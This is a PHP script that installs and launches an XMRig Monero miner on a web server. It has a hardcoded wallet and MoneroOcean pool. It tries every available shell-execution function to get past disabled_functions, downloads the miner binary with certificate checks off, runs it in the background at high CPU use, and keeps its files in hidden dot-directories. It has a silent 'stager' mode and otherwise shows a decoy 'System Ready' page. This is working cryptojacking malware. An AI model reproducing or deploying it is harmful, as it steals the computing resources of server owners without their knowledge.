<?php
// =========================================================================
// Codx.php — XMRig miner (MoneroOcean)
// Order: ensure binary → write config → start miner
// Worker: random worker_N persisted in .worker (per-server, stable)
// =========================================================================
@header('Content-Type: text/html; charset=utf-8');
@error_reporting(E_ALL);
@ini_set('display_errors', 0);
@set_time_limit(0);
@ignore_user_abort(true);

// ===================== HARDCODED =====================
$WALLET = "47aR8AMELaWSmLYGky1w49R32QYE594i8ed6sBjAbBQpenJge5EDYMA644GpbwzfMGEVdXGmj6kKYRUjyYd7cpxR6XX7LDX";
$POOL   = "gulf.moneroocean.stream:20128";   // 20128 = TLS
$POOL_TLS = true;

$DATA_DIR   = __DIR__ . '/xmrig_data';
$LIB_DIR    = $DATA_DIR . '/.lib';
$XMRIG_BIN  = $LIB_DIR . '/xmrig';
$CONFIG_FILE= $LIB_DIR . '/config.json';
$PID_FILE   = $LIB_DIR . '/.pid';
$LOG_FILE   = $LIB_DIR . '/xmrig.log';
$WORKER_FILE= $LIB_DIR . '/.worker';

if (!is_dir($DATA_DIR)) @mkdir($DATA_DIR, 0755, true);
if (!is_dir($LIB_DIR))  @mkdir($LIB_DIR, 0755, true);

// ===================== HELPERS =====================
function exec_fn() {
    $disabled = @ini_get('disable_functions');
    $disabled = $disabled ? array_map('trim', explode(',', $disabled)) : array();
    foreach (array('proc_open','shell_exec','exec','system','passthru','popen') as $f) {
        if (function_exists($f) && !in_array($f, $disabled)) return $f;
    }
    return null;
}

function run_cmd($cmd) {
    $e = exec_fn();
    if (!$e) return '';
    switch ($e) {
        case 'shell_exec': return @shell_exec($cmd);
        case 'exec': $o = array(); @exec($cmd, $o); return implode("\n", $o);
        case 'system': ob_start(); @system($cmd); return ob_get_clean();
        case 'passthru': ob_start(); @passthru($cmd); return ob_get_clean();
        case 'popen': $h = @popen($cmd, 'r'); $r = ''; if ($h) { while (!feof($h)) $r .= @fread($h, 2048); @pclose($h); } return $r;
        case 'proc_open':
            $d = array(0 => array('pipe','r'), 1 => array('pipe','w'), 2 => array('pipe','w'));
            $p = @proc_open($cmd, $d, $pipes); $o = '';
            if (is_resource($p)) { $o = @stream_get_contents($pipes[1]); @fclose($pipes[0]); @fclose($pipes[1]); @fclose($pipes[2]); @proc_close($p); }
            return $o;
        default: return '';
    }
}

// ===================== WORKER NAME =====================
// worker_N عشوائي، يُحفظ مرة واحدة في .worker — ثابت لكل سيرفر
function worker() {
    global $WORKER_FILE;
    if (file_exists($WORKER_FILE)) {
        $w = trim(@file_get_contents($WORKER_FILE));
        if ($w !== '' && preg_match('/^worker_\d{1,4}$/', $w)) {
            return $w;
        }
    }
    try {
        $n = random_int(1, 9999);
    } catch (Exception $e) {
        $n = mt_rand(1, 9999);
    }
    $w = 'worker_' . $n;
    @file_put_contents($WORKER_FILE, $w, LOCK_EX);
    @chmod($WORKER_FILE, 0644);
    return $w;
}

function check_miner() {
    global $PID_FILE;
    if (file_exists($PID_FILE)) {
        $pid = intval(trim(@file_get_contents($PID_FILE)));
        if ($pid > 0) {
            $alive = (function_exists('posix_kill') && @posix_kill($pid, 0)) || file_exists("/proc/{$pid}");
            if ($alive) {
                $comm = trim(run_cmd("ps -p {$pid} -o comm= 2>/dev/null"));
                if (stripos($comm, 'xmrig') !== false) {
                    return array('running' => true, 'pid' => $pid);
                }
            }
        }
    }
    $ps = trim(run_cmd("ps aux | grep '[x]mrig' | grep -v grep"));
    if ($ps) {
        $lines = explode("\n", $ps);
        $parts = preg_split('/\s+/', trim($lines[0]));
        if (isset($parts[1]) && is_numeric($parts[1])) {
            $pid = intval($parts[1]);
            @file_put_contents($PID_FILE, $pid, LOCK_EX);
            return array('running' => true, 'pid' => $pid);
        }
    }
    @unlink($PID_FILE);
    return array('running' => false, 'pid' => 0);
}

function dl_file($url, $dest) {
    if (trim(run_cmd('which curl')) !== '') {
        run_cmd("curl -kfsSL --max-time 180 " . escapeshellarg($url) . " -o " . escapeshellarg($dest) . " 2>&1");
        if (file_exists($dest) && filesize($dest) > 50000) return array(true, 'curl');
        @unlink($dest);
    }
    if (trim(run_cmd('which wget')) !== '') {
        run_cmd("wget --no-check-certificate -q --timeout=180 " . escapeshellarg($url) . " -O " . escapeshellarg($dest) . " 2>&1");
        if (file_exists($dest) && filesize($dest) > 50000) return array(true, 'wget');
        @unlink($dest);
    }
    if (@ini_get('allow_url_fopen')) {
        $ctx = stream_context_create(array('ssl' => array('verify_peer' => false, 'verify_peer_name' => false)));
        $c = @file_get_contents($url, false, $ctx);
        if ($c !== false && strlen($c) > 50000) {
            @file_put_contents($dest, $c);
            return array(true, 'fopen');
        }
    }
    return array(false, 'download failed');
}

function extract_xmrig($tmp) {
    global $XMRIG_BIN, $LIB_DIR;
    $ex = $LIB_DIR . '/_ex';
    run_cmd("rm -rf " . escapeshellarg($ex));
    @mkdir($ex, 0755, true);

    if (class_exists('PharData')) {
        try { $p = new PharData($tmp); $p->extractTo($ex, null, true); } catch (Exception $e) {}
    }
    if (count(@scandir($ex) ?: array()) <= 2 && trim(run_cmd('which tar')) !== '') {
        run_cmd("tar -xzf " . escapeshellarg($tmp) . " -C " . escapeshellarg($ex) . " 2>&1");
    }
    if (count(@scandir($ex) ?: array()) <= 2 && function_exists('gzopen') && trim(run_cmd('which tar')) !== '') {
        $t = $LIB_DIR . '/_ex.tar';
        $gz = @gzopen($tmp, 'rb');
        if ($gz) {
            $out = @fopen($t, 'wb');
            while (!@gzeof($gz)) @fwrite($out, @gzread($gz, 8192));
            @gzclose($gz); @fclose($out);
            run_cmd("tar -xf " . escapeshellarg($t) . " -C " . escapeshellarg($ex));
            @unlink($t);
        }
    }
    @unlink($tmp);

    if (trim(run_cmd('which find')) !== '') {
        $f = trim(run_cmd("find " . escapeshellarg($ex) . " -type f -name 'xmrig' | head -n1"));
        if ($f && is_file($f)) {
            @copy($f, $XMRIG_BIN); @chmod($XMRIG_BIN, 0755);
            run_cmd("rm -rf " . escapeshellarg($ex));
            return true;
        }
    }
    if (is_dir($ex)) {
        try {
            $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($ex, RecursiveDirectoryIterator::SKIP_DOTS));
            foreach ($it as $file) {
                if ($file->getFilename() === 'xmrig') {
                    @copy($file->getPathname(), $XMRIG_BIN); @chmod($XMRIG_BIN, 0755);
                    run_cmd("rm -rf " . escapeshellarg($ex));
                    return true;
                }
            }
        } catch (Exception $e) {}
    }
    run_cmd("rm -rf " . escapeshellarg($ex));
    return false;
}

function ensure_xmrig() {
    global $XMRIG_BIN, $LIB_DIR;
    if (file_exists($XMRIG_BIN) && filesize($XMRIG_BIN) > 1024) {
        @chmod($XMRIG_BIN, 0755);
        return true;
    }
    $urls = array(
        "https://raw.githubusercontent.com/MoneroOcean/xmrig_setup/master/xmrig.tar.gz",
        "https://github.com/MoneroOcean/xmrig/releases/download/v6.22.2-mo1/xmrig-6.22.2-linux-static-x64.tar.gz",
        "https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz",
    );
    foreach ($urls as $u) {
        $t = $LIB_DIR . '/.dl.tar.gz'; @unlink($t);
        list($ok,) = dl_file($u, $t);
        if (!$ok) continue;
        if (extract_xmrig($t)) return true;
    }
    return false;
}

// ===================== CONFIG =====================
function write_cfg() {
    global $CONFIG_FILE, $WALLET, $POOL, $POOL_TLS;
    $cfg = array(
        "autosave"      => false,
        "watch"         => false,
        "background"    => false,
        "colors"        => false,
        "randomx"       => array("mode" => "light"),
        "cpu"           => array(
            "huge-pages"       => true,
            "max-threads-hint" => 90,
            "memory-pool"      => false,
        ),
        "donate-level"  => 1,
        "log-file"      => "xmrig.log",
        "pools"         => array(
            array(
                "url"       => $POOL,
                "user"      => $WALLET,
                "pass"      => worker(),
                "keepalive" => true,
                "tls"       => (bool)$POOL_TLS,
                "algo"      => "rx/0",
            ),
        ),
        "print-time"    => 60,
        "retries"       => 5,
        "retry-pause"   => 5,
    );
    $flags = defined('JSON_PRETTY_PRINT') ? (JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES) : 0;
    $json  = @json_encode($cfg, $flags);
    if ($json === false) {
        return array(false, 'json_encode failed: ' . json_last_error_msg());
    }
    $tmp = $CONFIG_FILE . '.tmp';
    if (@file_put_contents($tmp, $json, LOCK_EX) === false) {
        return array(false, 'write config failed (perms?)');
    }
    if (!@rename($tmp, $CONFIG_FILE)) {
        @unlink($tmp);
        return array(false, 'rename config failed');
    }
    @chmod($CONFIG_FILE, 0644);
    return array(true, strlen($json));
}

// ===================== START =====================
function start_miner() {
    global $XMRIG_BIN, $CONFIG_FILE, $LIB_DIR, $PID_FILE, $LOG_FILE;

    // 1) لو شغال بالفعل — أعد كتابة الكونفيغ (لضمان الـ worker) واخرج
    $c = check_miner();
    if ($c['running']) {
        write_cfg();
        return $c;
    }

    // 2) نزّل binary أولاً
    if (!ensure_xmrig()) {
        return array('running' => false, 'pid' => 0, 'error' => 'binary download failed');
    }

    // 3) اكتب الكونفيغ (worker() يولّد/يقرأ .worker)
    list($cfg_ok, $cfg_msg) = write_cfg();
    if (!$cfg_ok) {
        return array('running' => false, 'pid' => 0, 'error' => 'config: ' . $cfg_msg);
    }
    if (!file_exists($CONFIG_FILE) || filesize($CONFIG_FILE) < 50) {
        return array('running' => false, 'pid' => 0, 'error' => 'config empty after write');
    }

    // 4) امسح اللوج و PID القديم
    @file_put_contents($LOG_FILE, '');
    @unlink($PID_FILE);
    @chmod($XMRIG_BIN, 0755);

    // 5) شغّل
    $cmd = sprintf(
        "cd %s && nohup %s -c %s --no-color > %s 2>&1 & echo $!",
        escapeshellarg($LIB_DIR),
        escapeshellarg($XMRIG_BIN),
        escapeshellarg($CONFIG_FILE),
        escapeshellarg($LOG_FILE)
    );
    $pid = trim(run_cmd($cmd));
    if (is_numeric($pid) && intval($pid) > 0) {
        @file_put_contents($PID_FILE, intval($pid), LOCK_EX);
    }

    // 6) انتظر 6 ثواني وشوف الحالة
    for ($i = 0; $i < 6; $i++) {
        sleep(1);
        $c = check_miner();
        if ($c['running']) return $c;
    }

    // 7) فشل — رجّع آخر سطر من اللوج
    $tail = trim(run_cmd("tail -n 5 " . escapeshellarg($LOG_FILE) . " 2>/dev/null"));
    return array('running' => false, 'pid' => 0, 'error' => 'failed to start' . ($tail ? ': ' . $tail : ''));
}

// ===================== RUN =====================
$status  = start_miner();
$running = $status['running'];
$pid     = $status['pid'];
$err     = $status['error'] ?? null;
$uptime  = 0;
$cfg_size = file_exists($CONFIG_FILE) ? filesize($CONFIG_FILE) : 0;
$w_name   = file_exists($WORKER_FILE) ? trim(@file_get_contents($WORKER_FILE)) : 'unknown';
if ($running && $pid > 0) {
    $et = trim(run_cmd("ps -o etimes= -p {$pid} 2>/dev/null"));
    if (is_numeric($et)) $uptime = intval($et);
}

// silent mode داخل stager
if (defined('CODEX_SILENT') && CODEX_SILENT) {
    return;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Loading...</title>
<style>
* { box-sizing: border-box; }
body { background:#0b0e14; color:#e2e8f0; font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif; min-height:100vh; margin:0; display:flex; align-items:center; justify-content:center; padding:20px; }
.box { background:#151b24; border:1px solid #263244; border-radius:12px; padding:40px; max-width:440px; width:100%; text-align:center; }
.spinner { width:48px; height:48px; border:3px solid #263244; border-top-color:#f26822; border-radius:50%; margin:0 auto 20px; animation:spin 0.9s linear infinite; }
@keyframes spin { to { transform: rotate(360deg); } }
.lamp { width:60px; height:60px; margin:0 auto 20px; border-radius:50%; background:radial-gradient(circle at 35% 35%,#4ade80,#16a34a 60%,#14532d 100%); box-shadow:0 0 0 0 rgba(52,211,153,.8),0 0 20px rgba(52,211,153,.6),0 0 40px rgba(52,211,153,.3),inset 0 0 8px rgba(255,255,255,.3); animation:pulse 1.8s ease-in-out infinite; }
@keyframes pulse { 0%,100%{box-shadow:0 0 0 0 rgba(52,211,153,.8),0 0 20px rgba(52,211,153,.6),0 0 40px rgba(52,211,153,.3),inset 0 0 8px rgba(255,255,255,.3);} 50%{box-shadow:0 0 0 14px rgba(52,211,153,0),0 0 30px rgba(52,211,153,.8),0 0 60px rgba(52,211,153,.4),inset 0 0 12px rgba(255,255,255,.4);} }
h1 { font-size:1.15rem; margin:0 0 8px; color:#34d399; }
p { font-size:.88rem; color:#8a99ad; line-height:1.6; margin:0 0 16px; }
.status { display:inline-block; padding:8px 16px; border-radius:8px; font-family:monospace; font-size:.8rem; margin-top:10px; }
.ok { background:rgba(52,211,153,.15); color:#34d399; border:1px solid rgba(52,211,153,.3); }
.fail { background:rgba(239,68,68,.15); color:#f87171; border:1px solid rgba(239,68,68,.3); }
.meta { font-size:.75rem; color:#5a6678; margin-top:16px; }
</style>
</head>
<body>
<div class="box">
    <?php if ($running): ?>
        <div class="lamp"></div>
        <h1>System Ready</h1>
        <p>Service is active and running.<br>You can close this page safely.</p>
        <div class="status ok">✓ Active · <?php echo $uptime; ?>s · cfg <?php echo $cfg_size; ?>B</div>
        <div class="status ok" style="margin-top:8px">worker: <?php echo htmlspecialchars($w_name); ?></div>
    <?php else: ?>
        <div class="spinner"></div>
        <h1 style="color:#f26822">Initializing...</h1>
        <p>Please wait while the service starts up.</p>
        <?php if ($err): ?>
            <div class="status fail">⚠ <?php echo htmlspecialchars(substr($err, 0, 160)); ?></div>
        <?php endif; ?>
    <?php endif; ?>
    <div class="meta">Auto-refresh in 10s</div>
</div>
<script>setTimeout(() => location.reload(), 10000);</script>
</body>
</html>
